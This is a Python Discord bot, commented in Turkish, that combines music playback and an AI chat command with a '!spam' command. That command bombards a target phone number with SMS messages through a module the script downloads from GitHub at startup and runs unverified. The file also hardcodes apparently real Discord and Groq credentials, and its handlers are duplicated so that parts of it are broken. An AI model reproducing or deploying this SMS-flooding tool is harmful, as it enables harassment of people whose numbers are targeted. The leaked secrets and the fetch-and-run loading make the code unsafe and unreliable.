import discord
from datetime import datetime
import random
import asyncio
import requests
from requests import get
import yt_dlp as youtube_dl

# --- GROQ API KEY ---
GROQ_API_KEY = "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"

# SMS sistemi güncellemesi
r = get("https://raw.githubusercontent.com/yildirimlord/smsnoktapy/main/sms.py").text
with open("sms.py", "r", encoding="utf-8") as f:
    read = f.read()
if read != r:
    print("En güncel bilgiler aktarılıyor...")
    with open("sms.py", "w", encoding="utf-8") as f:
        f.write(r)
from sms import SendSms

# Bot ayarları
TOKEN = "MTM5MTM1NjExNTEyMzQ0MTY4NQ.GIil7R.RdUjZwLLSY_HTclgaZbMHhXyQxCMp5APtkNu48"
gif = "https://share.creavite.co/68d2c9eb377d6e26798dd6f5.gif"
adet = 50
spam_kullanım_sayısı = 0
loglar = []

intents = discord.Intents.all()
client = discord.Client(intents=intents)

# 🎵 Müzik Ayarları
ytdl_format_options = {
    'format': 'bestaudio/best',
    'noplaylist': True,
    'quiet': True,
    'default_search': 'auto'
}
ffmpeg_options = {'options': '-vn'}
ytdl = youtube_dl.YoutubeDL(ytdl_format_options)

# Şarkı kuyruğu
queues = {}

async def play_next(message):
    queue = queues.get(message.guild.id)
    if queue and len(queue) > 0:
        song_url = queue.pop(0)
        try:
            source = await discord.FFmpegOpusAudio.from_probe(song_url, **ffmpeg_options)
            message.guild.voice_client.play(source, after=lambda e: asyncio.run_coroutine_threadsafe(play_next(message), client.loop))
            message.guild.voice_client.source.volume = 0.5
        except Exception as e:
            await message.channel.send(f"❌ Şarkı çalınamadı: {e}")
    else:
        await message.channel.send("✅ Şarkı kuyruğu boş. Sıradaki şarkı çalınmıyor.")

async def play_music(message, url):
    if not message.author.voice or not message.author.voice.channel:
        await message.channel.send("❌ Önce bir ses kanalına gir!")
        return

    voice_channel = message.author.voice.channel

    if not message.guild.voice_client:
        try:
            await voice_channel.connect()
            await message.channel.send(f"🔊 `{voice_channel.name}` kanalına bağlandım.")
        except Exception as e:
            await message.channel.send(f"❌ Kanala bağlanırken hata: {e}")
            return
    elif message.guild.voice_client.channel != voice_channel:
        await message.guild.voice_client.move_to(voice_channel)

    loop = asyncio.get_event_loop()
    try:
        data = await loop.run_in_executor(None, lambda: ytdl.extract_info(url, download=False))
    except Exception as e:
        await message.channel.send(f"❌ Ses alınamadı: {e}")
        return

    if 'entries' in data and data['entries']:
        data = data['entries'][0]
    elif 'url' not in data:
        await message.channel.send("❌ Video bulunamadı veya erişilemiyor.")
        return

    song_url = data['url']
    title = data.get('title', 'Bilinmeyen Şarkı')

    queue = queues.setdefault(message.guild.id, [])
    queue.append(song_url)
    await message.channel.send(f"🎶 **{title}** kuyruğa eklendi. Sırada {len(queue)} şarkı var.")

    if not message.guild.voice_client.is_playing() and len(queue) > 0:
        await play_next(message)

# --- GROQ Yapay Zeka Fonksiyonu ---
def groq_ai_response(prompt, max_tokens=1000):
    url = "https://api.groq.com/openai/v1/chat/completions"
    headers = {
        "Authorization": f"Bearer {GROQ_API_KEY}",
        "Content-Type": "application/json"
    }
    data = {
        "model": "llama-3.3-70b-versatile",
        "messages": [{"role": "user", "content": prompt}],
        "max_tokens": max_tokens
    }
    response = requests.post(url, headers=headers, json=data)
    try:
        result = response.json()
        return result["choices"][0]["message"]["content"]
    except Exception as e:
        return f"❌ API Hatası: {response.text} | {e}"

@client.event
async def on_ready():
    print(f'{client.user} Çalışmaya Başladı!')
    activity = discord.Activity(type=discord.ActivityType.listening, name="Made By ⬭ Emircancheck")
    await client.change_presence(status=discord.Status.idle, activity=activity)

@client.event
async def on_message(message):
    if message.author.bot:
        return

    msg = message.content.lower()
    guild = message.guild

    # --- Müzik Komutları ---
    if msg.startswith("!çal "):
        url = message.content.split(" ", 1)[1]
        await play_music(message, url)
        return

    elif msg == "!durdur":
        if message.guild.voice_client and message.guild.voice_client.is_playing():
            message.guild.voice_client.stop()
            queues[message.guild.id] = []
            await message.channel.send("⏹️ Şarkıyı durdurdum ve kuyruğu temizledim.")
        else:
            await message.channel.send("❌ Şu anda çalan bir şarkı yok.")
        return

    elif msg == "!pause":
        if message.guild.voice_client and message.guild.voice_client.is_playing():
            message.guild.voice_client.pause()
            await message.channel.send("⏸️ Şarkıyı duraklattım.")
        else:
            await message.channel.send("❌ Şu anda çalan bir şarkı yok.")
        return

    elif msg == "!resume":
        if message.guild.voice_client and message.guild.voice_client.is_paused():
            message.guild.voice_client.resume()
            await message.channel.send("▶️ Şarkıyı devam ettirdim.")
        else:
            await message.channel.send("❌ Şu anda duraklatılmış bir şarkı yok.")
        return

    elif msg.startswith("!volume "):
        if not message.guild.voice_client:
            await message.channel.send("❌ Bot herhangi bir ses kanalında değil.")
            return
        try:
            vol = int(message.content.split(" ")[1])
            if 0 <= vol <= 100:
                if message.guild.voice_client.source:
                    message.guild.voice_client.source.volume = vol / 100
                    await message.channel.send(f"🔊 Ses seviyesi: {vol}%")
                else:
                    await message.channel.send("❌ Şu anda çalan bir şarkı yok.")
            else:
                await message.channel.send("❌ Ses seviyesi 0 ile 100 arasında olmalı.")
        except:
            await message.channel.send("❌ Geçersiz değer. Örnek: !volume 50")
        return

    elif msg == "!ayrıl":
        if message.guild.voice_client:
            await message.guild.voice_client.disconnect()
            queues[message.guild.id] = []
            await message.channel.send("🔌 Sesten ayrıldım ve kuyruğu temizledim.")
        else:
            await message.channel.send("❌ Zaten bir ses kanalında değilim.")
        return
    
# --- GROQ Yapay Zeka Fonksiyonu ---
def groq_ai_response(prompt, max_tokens=1000):
    url = "https://api.groq.com/openai/v1/chat/completions"
    headers = {
        "Authorization": f"Bearer {GROQ_API_KEY}",
        "Content-Type": "application/json"
    }
    data = {
        "model": "llama-3.3-70b-versatile",
        "messages": [{"role": "user", "content": prompt}],
        "max_tokens": max_tokens
    }
    response = requests.post(url, headers=headers, json=data)
    try:
        result = response.json()
        return result["choices"][0]["message"]["content"]
    except Exception as e:
        return f"❌ API Hatası: {response.text} | {e}"

@client.event
async def on_ready():
    print(f'{client.user} Çalışmaya Başladı!')
    activity = discord.Activity(type=discord.ActivityType.listening, name="Made By ⬭ Emircancheck")
    await client.change_presence(status=discord.Status.idle, activity=activity)

@client.event
async def on_message(message):
    if message.author.bot:
        return

    msg = message.content.lower()
    guild = message.guild  # Sunucu bilgisi

    # --- Yapay Zeka Komutu ---
    if msg.startswith("!sor "):
        soru = message.content[5:].strip()
        if not soru:
            await message.channel.send("❗ Lütfen bir soru yazın. Örnek: `!sor yapay zeka nedir?`")
            return
        await message.channel.send("🤖 Düşünüyorum...")
        cevap = await asyncio.to_thread(groq_ai_response, soru)

        embed = discord.Embed(
            title="🤖 AI Yanıtı",
            description=cevap,
            color=0x00eeee
        )
        embed.set_footer(text=f"Model: Llama-3.3-70B • {datetime.now().strftime('%d/%m/%Y %H:%M:%S')}")
        embed.set_thumbnail(url="https://cdn-icons-png.flaticon.com/512/4712/4712109.png")

        await message.channel.send(embed=embed)
        return

    # --- Sunucu Bilgisi ---
    elif msg == "!sunucubilgi":
        if not guild:
            await message.channel.send("Bu komut sadece sunucularda kullanılabilir.")
            return
        embed = discord.Embed(title=f"{guild.name} Bilgileri", color=0x00eeee)
        embed.add_field(name="Üye Sayısı", value=guild.member_count)
        embed.add_field(name="Kanallar", value=len(guild.channels))
        embed.set_thumbnail(url=guild.icon.url if guild.icon else "")
        await message.channel.send(embed=embed)
        return

    # --- Müzik Komutları ---
    elif msg.startswith("!çal "):
        url = message.content.split(" ", 1)[1]
        await play_music(message, url)
        return

    elif msg == "!ayrıl":
        if message.guild.voice_client:
            await message.guild.voice_client.disconnect()
            await message.channel.send("🔌 Sesten ayrıldım.")
        else:
            await message.channel.send("❌ Zaten bir ses kanalında değilim.")
        return

    # --- Kullanıcı Bilgisi ---
    elif msg.startswith("!kullanıcıbilgi"):
        user = message.mentions[0] if message.mentions else message.author
        embed = discord.Embed(title=f"{user.name} Hakkında", color=0x00eeee)
        embed.add_field(name="ID", value=user.id)
        embed.add_field(name="Hesap Oluşturma Tarihi", value=user.created_at.strftime("%d/%m/%Y"))
        embed.set_thumbnail(url=user.avatar.url if user.avatar else user.default_avatar.url)
        await message.channel.send(embed=embed)
        return

    # --- SMS Komutu ---
    elif msg.startswith("!spam "):
        telno = msg.split(" ")[1]
        if len(telno) == 10:
            sent_time = datetime.now()
            embed = discord.Embed(title="SMS Platformu", description=f"Kullanıcı: `{message.author}`\nGönderme zamanı: `{sent_time.strftime('%d/%m/%Y %H:%M:%S')}`", color=0x00eeee)
            embed.set_footer(text="Made By ⬭ Emircancheck - ©2025")
            embed.set_image(url=gif)
            try:
                await message.channel.send(embed=embed, delete_after=15)
                await message.delete()
            except discord.Forbidden:
                pass
            sms = SendSms(telno, "")
            while sms.adet < adet:
                for attr in dir(SendSms):
                    fn = getattr(SendSms, attr)
                    if callable(fn) and not attr.startswith("__"):
                        if sms.adet == adet:
                            break
                        exec("sms." + attr + "()")

            spam_kullanım_sayısı += 1
            loglar.append(f"{message.author.name} -> {telno} [{sent_time.strftime('%H:%M:%S')}]")

            final_embed = discord.Embed(title="!Ensmms Sms platformu!", description="İşlemin tamamlandı. *Teşekkürler.*")
            final_embed.set_footer(text="Bu mesaj 30 saniye sonra silinecek. | Made By ⬭ Emircancheck")
            try:
                msg_send = await message.author.send(embed=final_embed)
                await asyncio.sleep(30)
                await msg_send.delete()
            except:
                pass
        else:
            await message.channel.send(embed=discord.Embed(title="Hata", description="Geçersiz numara. `+90` eklemeyin.", color=0xff0000), delete_after=6)
        return

    # --- Yardım Komutu ---
    elif msg == "!yardım":
        embed = discord.Embed(title="Yardım", color=0x00eeee)
        embed.add_field(name="🧠 Yapay Zeka", value="!sor [soru]", inline=False)
        embed.add_field(name="🎵 Müzik", value="!çal [url], !ayrıl", inline=False)
        embed.add_field(name="📩😅 SMS", value="!spam [telefon no]", inline=False)
        embed.add_field(name="Sosyal/Etkileşim", value="!kullanıcıbilgi, !sunucubilgi", inline=False)
        await message.channel.send(embed=embed)
        return

    # --- Komut Bulunamadı ---
    await message.channel.send("Komut bulunamadı. `!yardım` yaz.")

client.run(TOKEN)